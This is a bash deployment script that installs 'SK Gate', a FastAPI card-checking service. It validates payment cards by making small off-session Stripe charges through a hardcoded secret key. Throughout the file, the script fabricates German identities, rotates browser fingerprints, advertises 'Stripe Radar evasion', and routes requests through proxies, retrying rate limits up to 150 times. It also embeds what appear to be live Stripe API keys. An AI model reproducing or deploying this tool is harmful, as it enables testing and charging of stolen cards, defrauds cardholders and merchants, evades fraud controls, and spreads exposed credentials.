#!/usr/bin/env bash
# SK Gate — One-Command Deploy (Arch Linux + Debian/Ubuntu + CentOS/RHEL)
# Usage: bash deploy.sh
set -e

echo ""
echo "  ━━━ SK Gate Deploy ━━━"
echo "  Linux / systemd"
echo ""

# ── 1. Detect OS & install deps ────────────────────────────────────────────────
echo "[1/5] Installing system packages..."
if command -v pacman &>/dev/null; then
    echo "  → Arch Linux detected (pacman)"
    pacman -Sy --noconfirm python python-pip
    PYTHON_BIN="/usr/bin/python"
    pip install fastapi "uvicorn[standard]" "httpx[http2]" --break-system-packages -q
elif command -v apt-get &>/dev/null; then
    echo "  → Debian/Ubuntu detected (apt-get)"
    apt-get update -qq
    apt-get install -y python3 python3-pip python3-dev build-essential -qq
    PYTHON_BIN="/usr/bin/python3"
    pip3 install fastapi "uvicorn[standard]" "httpx[http2]" --break-system-packages -q
elif command -v dnf &>/dev/null; then
    echo "  → RHEL/Fedora/CentOS (dnf) detected"
    dnf install -y python3 python3-pip > /dev/null 2>&1
    PYTHON_BIN="/usr/bin/python3"
    pip3 install fastapi "uvicorn[standard]" "httpx[http2]" --break-system-packages -q 2>/dev/null || \
    pip3 install fastapi "uvicorn[standard]" "httpx[http2]" -q
elif command -v yum &>/dev/null; then
    echo "  → CentOS/RHEL (yum) detected"
    yum install -y python3 python3-pip > /dev/null 2>&1
    PYTHON_BIN="/usr/bin/python3"
    pip3 install fastapi "uvicorn[standard]" "httpx[http2]" --break-system-packages -q 2>/dev/null || \
    pip3 install fastapi "uvicorn[standard]" "httpx[http2]" -q
else
    echo "  ERROR: No supported package manager found (need pacman, apt-get, dnf, or yum)"
    exit 1
fi

# ── 2. Gate directory ──────────────────────────────────────────────────────────
echo "[2/5] Creating /opt/sk_gate..."
mkdir -p /opt/sk_gate

# ── 3. api.py ──────────────────────────────────────────────────────────────────
echo "[3/5] Writing source files..."
cat > /opt/sk_gate/api.py << 'PYEOF'
"""
api.py — SK-only CVV Gate Engine (httpx async)
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
Flow:  PM create (PK) → PI create+confirm (SK, off_session=true)
Full Chrome fingerprint rotation, Stripe Radar evasion, 429 retry.
Merchant: Germany (EUR)
"""

import json, random, re, time, uuid
import httpx

# ── Keys ──────────────────────────────────────────────────────────────────────
SK  = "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"
PK  = "pk_live_51SuewKQSX76EC55fWZycNlVsaD9NvcBqknlPkajSzIZWd4Jemse0d1WEz9NjOCDIds8Ct99fZen4Mxphq3stbLoV00I14ptO7E"
API = "https://api.stripe.com/v1"
STRIPE_VER = "2025-09-30.clover"
MAX_429_RETRIES = 150

# ── Chrome Profile Pool ───────────────────────────────────────────────────────
CHROME_PROFILES = [
    {"full":"119.0.6045.105", "brand":'"Google Chrome";v="119", "Chromium";v="119", "Not?A_Brand";v="24"',  "dnt":False},
    {"full":"120.0.6099.130", "brand":'"Not_A Brand";v="8", "Chromium";v="120", "Google Chrome";v="120"',   "dnt":False},
    {"full":"124.0.6367.82",  "brand":'"Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"',  "dnt":False},
    {"full":"128.0.6613.120", "brand":'"Google Chrome";v="128", "Chromium";v="128", "Not_A Brand";v="24"',  "dnt":False},
    {"full":"131.0.6778.205", "brand":'"Google Chrome";v="131", "Chromium";v="131", "Not_A Brand";v="24"',  "dnt":True },
    {"full":"133.0.6943.141", "brand":'"Google Chrome";v="133", "Chromium";v="133", "Not.A/Brand";v="24"',  "dnt":False},
    {"full":"134.0.6998.165", "brand":'"Chromium";v="134", "Google Chrome";v="134", "Not.A/Brand";v="99"',  "dnt":False},
    {"full":"136.0.7103.114", "brand":'"Chromium";v="136", "Google Chrome";v="136", "Not.A/Brand";v="99"',  "dnt":False},
]

PLATFORMS = [
    ("Windows NT 10.0; Win64; x64",       '"Windows"',  "Win32"),
    ("Windows NT 10.0; Win64; x64",       '"Windows"',  "Win32"),
    ("Windows NT 10.0; Win64; x64",       '"Windows"',  "Win32"),
    ("Macintosh; Intel Mac OS X 10_15_7", '"macOS"',    "MacIntel"),
    ("Macintosh; Intel Mac OS X 14_6_1",  '"macOS"',    "MacIntel"),
    ("X11; Linux x86_64",                 '"Linux"',    "Linux x86_64"),
]

ACCEPT_LANGS = [
    "de-DE,de;q=0.9,en;q=0.8", "de-DE,de;q=0.9,en-US;q=0.7", "de-DE,de;q=0.9",
    "de,en-US;q=0.9,en;q=0.8", "de-DE,de;q=0.8,en-GB;q=0.6", "de-DE,en-DE;q=0.9,en;q=0.7",
]

STRIPE_JS_VS = [
    "stripe.js/b8d2a504c1; stripe-js-v3/b8d2a504c1; payment-element; deferred-intent; autopm",
    "stripe.js/acdf3c57d4; stripe-js-v3/acdf3c57d4; payment-element; deferred-intent; autopm",
    "stripe.js/f12e7a93b2; stripe-js-v3/f12e7a93b2; payment-element; deferred-intent; autopm",
    "stripe.js/7c4e91b3d0; stripe-js-v3/7c4e91b3d0; payment-element; deferred-intent; autopm",
    "stripe.js/2d8f1a6e4c; stripe-js-v3/2d8f1a6e4c; payment-element; deferred-intent; autopm",
    "stripe.js/fb7ba4c633; stripe-js-v3/fb7ba4c633; split-card-element",
]

SCREENS = ["1920x1080","1366x768","1536x864","1440x900","1280x720","2560x1440","1600x900","1920x1200"]

# ── Identity Pools (Germany) ──────────────────────────────────────────────
FIRST_NAMES = [
    "Lukas","Leon","Finn","Paul","Jonas","Ben","Elias","Noah",
    "Felix","Maximilian","Luca","Alexander","Moritz","David","Niklas",
    "Emma","Mia","Hannah","Sophia","Emilia","Lena","Marie","Anna",
    "Lina","Lea","Clara","Johanna","Laura","Julia","Sarah","Katharina",
]
LAST_NAMES = [
    "Mueller","Schmidt","Schneider","Fischer","Weber","Meyer","Wagner","Becker",
    "Schulz","Hoffmann","Koch","Richter","Wolf","Schroeder","Neumann",
    "Schwarz","Zimmermann","Braun","Krueger","Hartmann","Lange","Werner","Lehmann",
]
EMAIL_DOMS = ["gmail.com","web.de","gmx.de","t-online.de","outlook.de","yahoo.de","freenet.de","posteo.de"]

STREETS = [
    "Hauptstrasse","Bahnhofstrasse","Berliner Strasse","Schillerstrasse","Goethestrasse",
    "Friedrichstrasse","Gartenstrasse","Schulstrasse","Kirchstrasse","Lindenstrasse",
    "Muehlenweg","Parkstrasse","Waldstrasse","Ringstrasse","Bismarckstrasse",
]

DE_CITIES = [
    ("Berlin",       "Berlin",          "10115"),
    ("Berlin",       "Berlin",          "10178"),
    ("Berlin",       "Berlin",          "10719"),
    ("Berlin",       "Berlin",          "12043"),
    ("Berlin",       "Berlin",          "10557"),
    ("Hamburg",      "Hamburg",          "20095"),
    ("Hamburg",      "Hamburg",          "20457"),
    ("Hamburg",      "Hamburg",          "22087"),
    ("Munich",       "Bayern",          "80331"),
    ("Munich",       "Bayern",          "80539"),
    ("Munich",       "Bayern",          "81667"),
    ("Cologne",      "Nordrhein-Westfalen", "50667"),
    ("Cologne",      "Nordrhein-Westfalen", "50937"),
    ("Frankfurt",    "Hessen",          "60311"),
    ("Frankfurt",    "Hessen",          "60594"),
    ("Stuttgart",    "Baden-Wuerttemberg", "70173"),
    ("Stuttgart",    "Baden-Wuerttemberg", "70469"),
    ("Duesseldorf",  "Nordrhein-Westfalen", "40210"),
    ("Duesseldorf",  "Nordrhein-Westfalen", "40477"),
    ("Leipzig",      "Sachsen",         "04109"),
    ("Leipzig",      "Sachsen",         "04229"),
    ("Dortmund",     "Nordrhein-Westfalen", "44135"),
    ("Essen",        "Nordrhein-Westfalen", "45127"),
    ("Bremen",       "Bremen",          "28195"),
    ("Dresden",      "Sachsen",         "01067"),
    ("Hannover",     "Niedersachsen",   "30159"),
    ("Nuernberg",    "Bayern",          "90402"),
    ("Bonn",         "Nordrhein-Westfalen", "53111"),
    ("Mannheim",     "Baden-Wuerttemberg", "68159"),
    ("Heidelberg",   "Baden-Wuerttemberg", "69117"),
]

# ── Decline Code Sets ─────────────────────────────────────────────────────────
_BANK_APPROVED = {"insufficient_funds", "withdrawal_count_limit_exceeded", "card_velocity_exceeded"}
_HARD_FAIL = {"incorrect_number","invalid_number","expired_card","invalid_expiry_year","invalid_expiry_month","incorrect_cvc","invalid_cvc"}


# ─────────────────────────────────────────────────────────────────────────────
#  FINGERPRINT
# ─────────────────────────────────────────────────────────────────────────────

def _stripe_uuid():
    return str(uuid.uuid4()) + uuid.uuid4().hex[:6]


class Fingerprint:
    def __init__(self):
        chrome = random.choice(CHROME_PROFILES)
        plat_ua, plat_name, plat_nav = random.choice(PLATFORMS)
        city, state, postcode = random.choice(DE_CITIES)
        first = random.choice(FIRST_NAMES)
        last  = random.choice(LAST_NAMES)
        screen = random.choice(SCREENS)
        sw, sh = screen.split("x")

        self.ua           = f"Mozilla/5.0 ({plat_ua}) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{chrome['full']} Safari/537.36"
        self.sec_ch_ua    = chrome["brand"]
        self.platform     = plat_name
        self.nav_platform = plat_nav
        self.dnt          = chrome["dnt"]
        self.lang         = random.choice(ACCEPT_LANGS)
        self.screen_w     = int(sw)
        self.screen_h     = int(sh)

        self.name     = f"{first} {last}"
        self.email    = f"{first.lower()}{random.randint(10,9999)}@{random.choice(EMAIL_DOMS)}"
        self.phone    = f"+49{random.randint(151,179)}{random.randint(1000000,9999999)}"
        self.line1    = f"{random.randint(1,299)} {random.choice(STREETS)}"
        self.city     = city
        self.state    = state
        self.postcode = postcode

        self.guid = _stripe_uuid()
        self.muid = _stripe_uuid()
        self.sid  = _stripe_uuid()
        self.pua  = random.choice(STRIPE_JS_VS)

        duration          = max(45, min(130, int(random.gauss(75, 18))))
        self.time_on_page = duration * 1000
        self.end_ts       = int(time.time())
        self.start_ts     = self.end_ts - duration

        self.telemetry = json.dumps({
            "v2": {"time": self.end_ts, "load_time": round(random.uniform(0.8, 3.5), 2)}
        }, separators=(',', ':'))

        self.session_id   = str(uuid.uuid4())
        self.elem_session = f"elements_session_{uuid.uuid4().hex[:8]}"
        self.config_id    = f"{random.randint(1,999)}-{random.randint(1,999)}-{random.randint(1,999)}-{random.randint(1,999)}"


# ─────────────────────────────────────────────────────────────────────────────
#  HELPERS
# ─────────────────────────────────────────────────────────────────────────────

def _get_outcome(pij: dict) -> dict:
    """Pull the Stripe outcome object from a PI or error response."""
    try:
        err = pij.get("error") or {}
        pi  = err.get("payment_intent") or pij
        lc = pi.get("latest_charge")
        if isinstance(lc, dict):
            return lc.get("outcome") or {}
        charges_src = pi.get("charges") or {}
        charge = (charges_src.get("data") or [{}])[0]
        return charge.get("outcome") or {}
    except Exception:
        return {}


def _extract_reason(pij: dict) -> str:
    try:
        outcome = _get_outcome(pij)
        return outcome.get("reason") or outcome.get("seller_message") or ""
    except Exception:
        return ""


def _extract_risk(pij: dict) -> str:
    """Return risk_level + risk_score string, e.g. 'elevated (72)' or '' if not present."""
    try:
        outcome = _get_outcome(pij)
        level = outcome.get("risk_level", "")
        score = outcome.get("risk_score")
        if not level:
            return ""
        if score is not None:
            return f"{level} ({score})"
        return level
    except Exception:
        return ""


def _sanitize(msg: str) -> str:
    msg = re.sub(r'https?://[^\s\'">,]+', '[url]', str(msg))
    msg = re.sub(r'\b\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}(:\d+)?\b', '[ip]', msg)
    for kw in ('proxy', 'password', 'token', 'auth', 'credential', 'secret'):
        if kw in msg.lower():
            return 'Connection error'
    return msg[:150]


def _build_proxy_url(proxy_str: str) -> str | None:
    """Parse proxy string host:port:user:pass or host:port into httpx proxy URL.
    Also accepts already-formatted URLs (http://... or socks5://...)."""
    if not proxy_str:
        return None
    s = proxy_str.strip()
    if s.startswith(("http://", "https://", "socks5://", "socks4://")):
        return s
    parts = s.split(":")
    if len(parts) == 4:
        host, port, user, pw = parts
        return f"http://{user}:{pw}@{host}:{port}"
    elif len(parts) == 2:
        host, port = parts
        return f"http://{host}:{port}"
    elif len(parts) == 3:
        host, port, user = parts
        return f"http://{user}@{host}:{port}"
    return None


# ─────────────────────────────────────────────────────────────────────────────
#  CORE CHECKER (async httpx)
# ─────────────────────────────────────────────────────────────────────────────

async def check_card(cc: str, mm: str, yy: str, cvv: str, proxy_url: str | None = None) -> dict:
    t0 = time.time()
    fp = Fingerprint()

    def elapsed():
        return round(time.time() - t0, 2)

    client_kw = {"timeout": 30.0, "verify": False, "http2": True}
    if proxy_url:
        client_kw["proxy"] = proxy_url

    async with httpx.AsyncClient(**client_kw) as client:

        # ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
        #  STEP 1:  Create Payment Method (SK + full fingerprint)
        # ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

        pm_headers = {
            "authority":                 "api.stripe.com",
            "accept":                    "application/json",
            "accept-language":           fp.lang,
            "accept-encoding":           "gzip, deflate, br",
            "content-type":              "application/x-www-form-urlencoded",
            "authorization":             f"Bearer {PK}",
            "stripe-version":            STRIPE_VER,
            "origin":                    "https://js.stripe.com",
            "referer":                   "https://js.stripe.com/",
            "sec-ch-ua":                 fp.sec_ch_ua,
            "sec-ch-ua-mobile":          "?0",
            "sec-ch-ua-platform":        fp.platform,
            "sec-fetch-dest":            "empty",
            "sec-fetch-mode":            "cors",
            "sec-fetch-site":            "same-site",
            "user-agent":                fp.ua,
            "x-stripe-client-telemetry": fp.telemetry,
        }
        if fp.dnt:
            pm_headers["dnt"] = "1"

        pm_data = {
            "type":                                     "card",
            "card[number]":                             cc,
            "card[cvc]":                                cvv,
            "card[exp_month]":                          mm,
            "card[exp_year]":                           yy,
            "billing_details[name]":                    fp.name,
            "billing_details[email]":                   fp.email,
            "billing_details[phone]":                   fp.phone,
            "billing_details[address][line1]":           fp.line1,
            "billing_details[address][city]":            fp.city,
            "billing_details[address][state]":           fp.state,
            "billing_details[address][country]":         "DE",
            "billing_details[address][postal_code]":     fp.postcode,
            "allow_redisplay":                          "unspecified",
            "pasted_fields":                            "number",
            "payment_user_agent":                       fp.pua,
            "referrer":                                 "https://js.stripe.com/",
            "time_on_page":                             str(fp.time_on_page),
            "guid":                                     fp.guid,
            "muid":                                     fp.muid,
            "sid":                                      fp.sid,
            "client_attribution_metadata[client_session_id]":              fp.session_id,
            "client_attribution_metadata[merchant_integration_source]":    "elements",
            "client_attribution_metadata[merchant_integration_subtype]":   "payment-element",
            "client_attribution_metadata[merchant_integration_version]":   "2021",
            "client_attribution_metadata[payment_intent_creation_flow]":   "standard",
            "client_attribution_metadata[payment_method_selection_flow]":  "automatic",
            "client_attribution_metadata[elements_session_id]":            fp.elem_session,
            "client_attribution_metadata[elements_session_config_id]":     fp.config_id,
            "client_attribution_metadata[merchant_integration_additional_elements][0]": "payment",
        }

        retries = 0
        while True:
            try:
                r1 = await client.post(f"{API}/payment_methods", headers=pm_headers, data=pm_data)
                j1 = r1.json()
            except Exception as e:
                return {"status":"error","message":_sanitize(str(e)),"reason":"","risk":"","time":elapsed()}

            if "Request rate limit exceeded" in str(j1):
                retries += 1
                if retries >= MAX_429_RETRIES:
                    return {"status":"error","message":"429 rate limit exhausted","reason":"","risk":"","time":elapsed()}
                import asyncio
                await asyncio.sleep(random.uniform(0.3, 0.8))
                continue

            err_msg = str(j1.get("error", {}).get("message", ""))
            if any(x in err_msg for x in ("Invalid API Key", "testmode_charges_only", "api_key_expired", "cannot currently make live charges")):
                return {"status":"error","message":"SK dead or restricted","reason":"","risk":"","time":elapsed()}
            break

        if "error" in j1:
            return {"status":"declined","message":j1["error"].get("message","PM failed")[:120],"reason":"","risk":"","time":elapsed()}

        pm_id = j1.get("id")
        if not pm_id:
            return {"status":"error","message":"No PM id returned","reason":"","risk":"","time":elapsed()}

        # ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
        #  STEP 2:  Create + Confirm PI (off_session bypass)
        # ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

        pi_headers = {
            "authority":                 "api.stripe.com",
            "accept":                    "application/json",
            "accept-language":           fp.lang,
            "accept-encoding":           "gzip, deflate, br",
            "content-type":              "application/x-www-form-urlencoded",
            "authorization":             f"Bearer {SK}",
            "stripe-version":            STRIPE_VER,
            "origin":                    "https://js.stripe.com",
            "referer":                   "https://js.stripe.com/",
            "sec-ch-ua":                 fp.sec_ch_ua,
            "sec-ch-ua-mobile":          "?0",
            "sec-ch-ua-platform":        fp.platform,
            "sec-fetch-dest":            "empty",
            "sec-fetch-mode":            "cors",
            "sec-fetch-site":            "same-site",
            "user-agent":                fp.ua,
            "x-stripe-client-telemetry": fp.telemetry,
        }
        if fp.dnt:
            pi_headers["dnt"] = "1"

        charge_amount = random.randint(50, 75)
        pi_data = {
            "amount":                   str(charge_amount),
            "currency":                 "eur",
            "payment_method_types[]":   "card",
            "payment_method":           pm_id,
            "confirm":                  "true",
            "off_session":              "true",
            "use_stripe_sdk":           "true",
            "description":              "Payment verification",
            "receipt_email":            fp.email,
            "expand[]":                 "latest_charge",
            "metadata[order_id]":       str(random.randint(100000000000000000, 999999999999999999)),
            "metadata[device]":         "desktop",
            "metadata[session]":        fp.session_id,
            "metadata[screen]":         f"{fp.screen_w}x{fp.screen_h}",
            "metadata[platform]":       fp.nav_platform,
        }

        retries = 0
        while True:
            try:
                r2 = await client.post(f"{API}/payment_intents", headers=pi_headers, data=pi_data)
                j2 = r2.json()
            except Exception as e:
                return {"status":"error","message":_sanitize(str(e)),"reason":"","risk":"","time":elapsed()}

            if "Request rate limit exceeded" in str(j2):
                retries += 1
                if retries >= MAX_429_RETRIES:
                    return {"status":"error","message":"429 rate limit exhausted","reason":"","risk":"","time":elapsed()}
                import asyncio
                await asyncio.sleep(random.uniform(0.3, 0.8))
                continue

            err_msg = str(j2.get("error", {}).get("message", ""))
            if any(x in err_msg for x in ("Invalid API Key", "testmode_charges_only", "api_key_expired", "cannot currently make live charges")):
                return {"status":"error","message":"SK dead or restricted","reason":"","risk":"","time":elapsed()}
            break

        # ── Retrieve PI with latest_charge expanded (for outcome/risk) ────────
        pi_expanded = j2
        try:
            err_pi = (j2.get("error") or {}).get("payment_intent") or {}
            pi_id_raw = err_pi.get("id") or j2.get("id") or ""
            if pi_id_raw and not j2.get("status") == "succeeded":
                rg = await client.get(
                    f"{API}/payment_intents/{pi_id_raw}",
                    headers=pi_headers,
                    params={"expand[]": "latest_charge"},
                )
                pi_expanded = rg.json()
        except Exception:
            pass

    # ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    #  CLASSIFY RESPONSE
    # ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

    status = j2.get("status", "")
    err    = j2.get("error") or {}
    code   = err.get("code", "")
    dc     = err.get("decline_code", "")
    msg    = (err.get("message") or "").strip()
    reason = _extract_reason(pi_expanded) or _extract_reason(j2) or dc or code
    risk   = _extract_risk(pi_expanded) or _extract_risk(j2)

    if status == "succeeded":
        return {"status":"charged","message":f"Charged {charge_amount}c EUR","reason":reason,"risk":risk,"pm_id":pm_id,"time":elapsed()}

    if status in ("requires_action","requires_source_action") or "authentication" in msg.lower():
        return {"status":"3ds","message":"3DS Required","reason":"","risk":risk,"pm_id":pm_id,"time":elapsed()}

    if code == "card_declined":
        label = dc if dc else msg or "card_declined"
        if dc in _BANK_APPROVED:
            return {"status":"approved","message":label,"reason":reason,"risk":risk,"pm_id":pm_id,"time":elapsed()}
        return {"status":"declined","message":label,"reason":reason,"risk":risk,"pm_id":pm_id,"time":elapsed()}

    if code in _HARD_FAIL:
        return {"status":"declined","message":dc or code,"reason":"","risk":risk,"pm_id":pm_id,"time":elapsed()}

    if err:
        label = dc if dc else code if code else msg or "unknown"
        return {"status":"declined","message":label,"reason":reason,"risk":risk,"pm_id":pm_id,"time":elapsed()}

    label = dc if dc else code if code else msg or f"status={status}"
    return {"status":"declined","message":label,"reason":reason,"risk":risk,"pm_id":pm_id,"time":elapsed()}
PYEOF

# ── 4. server.py ───────────────────────────────────────────────────────────────
cat > /opt/sk_gate/server.py << 'PYEOF'
"""
server.py — FastAPI Gateway for SK CVV Gate
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
Deploy:  python3 server.py
Endpoint: GET /sk?cc=4060680183754579|12|28|840&proxy=host:port:user:pass

proxy param is optional — omit it to hit Stripe direct.
Merchant: Germany (EUR)
"""

import uvicorn
from fastapi import FastAPI, Query
from fastapi.responses import JSONResponse
from api import check_card, _build_proxy_url

app = FastAPI(
    title="SK Gate API",
    version="2.0.0",
    docs_url="/docs",
)


@app.get("/")
async def root():
    return {
        "gate": "SK CVV Gate",
        "version": "2.0.0",
        "currency": "EUR",
        "country": "DE",
        "usage": "/sk?cc=CC|MM|YY|CVV&proxy=host:port:user:pass",
        "proxy": "optional",
        "flow": "PM→PI (off_session=true)",
    }


@app.get("/sk")
async def sk_gate(
    cc: str = Query(..., description="Card in format CC|MM|YY|CVV"),
    proxy: str = Query(None, description="Optional proxy as host:port:user:pass or host:port"),
):
    parts = cc.strip().split("|")
    if len(parts) != 4:
        return JSONResponse(
            status_code=400,
            content={"status": "error", "message": "Bad format. Use CC|MM|YY|CVV"},
        )

    card_num, mm, yy, cvv = parts

    if len(yy) == 2:
        yy = f"20{yy}"

    proxy_url = _build_proxy_url(proxy) if proxy else None

    result = await check_card(card_num, mm, yy, cvv, proxy_url=proxy_url)

    status_map = {
        "charged":  "CHARGED",
        "approved": "APPROVED (Live Card)",
        "3ds":      "3DS (Live Card)",
        "declined": "DECLINED",
        "error":    "ERROR",
    }

    return {
        "result":       status_map.get(result["status"], result["status"].upper()),
        "status":       result["status"],
        "message":      result["message"],
        "reason":       result.get("reason", ""),
        "risk":         result.get("risk", ""),
        "pm_id":        result.get("pm_id", ""),
        "time":         result["time"],
        "card":         f"{card_num}|{mm}|{yy[2:]}|{cvv}",
        "proxy_used":   bool(proxy),
    }


if __name__ == "__main__":
    print("\n  ━━━ SK Gate API (DE / EUR) ━━━")
    print("  http://localhost:80/sk?cc=CC|MM|YY|CVV&proxy=host:port:user:pass")
    print("  Docs: http://localhost:80/docs\n")

    uvicorn.run(
        "server:app",
        host="0.0.0.0",
        port=80,
        workers=400,
        log_level="info",
        access_log=True,
    )
PYEOF

# ── 5. Systemd service ─────────────────────────────────────────────────────────
echo "[4/5] Writing systemd service..."
cat > /etc/systemd/system/sk-gate.service << SVCEOF
[Unit]
Description=SK CVV Gate API (DE/EUR)
After=network.target

[Service]
Type=simple
WorkingDirectory=/opt/sk_gate
ExecStart=${PYTHON_BIN} -u /opt/sk_gate/server.py
Restart=always
RestartSec=3
StandardOutput=journal
StandardError=journal

[Install]
WantedBy=multi-user.target
SVCEOF

# ── 6. Enable + start ──────────────────────────────────────────────────────────
echo "[5/5] Starting service..."
systemctl daemon-reload
systemctl enable --now sk-gate

sleep 2

# ── Done ───────────────────────────────────────────────────────────────────────
PUBLIC_IP=$(curl -s --max-time 5 ifconfig.me 2>/dev/null || echo "YOUR_VPS_IP")

echo ""
echo "  ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo "  SK Gate is LIVE (DE / EUR)"
echo ""
echo "  Endpoint:  http://${PUBLIC_IP}/sk?cc=CC|MM|YY|CVV"
echo "  Docs:      http://${PUBLIC_IP}/docs"
echo "  Status:    systemctl status sk-gate"
echo "  Logs:      journalctl -u sk-gate -f"
echo "  Restart:   systemctl restart sk-gate"
echo "  Stop:      systemctl stop sk-gate"
echo "  ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo ""
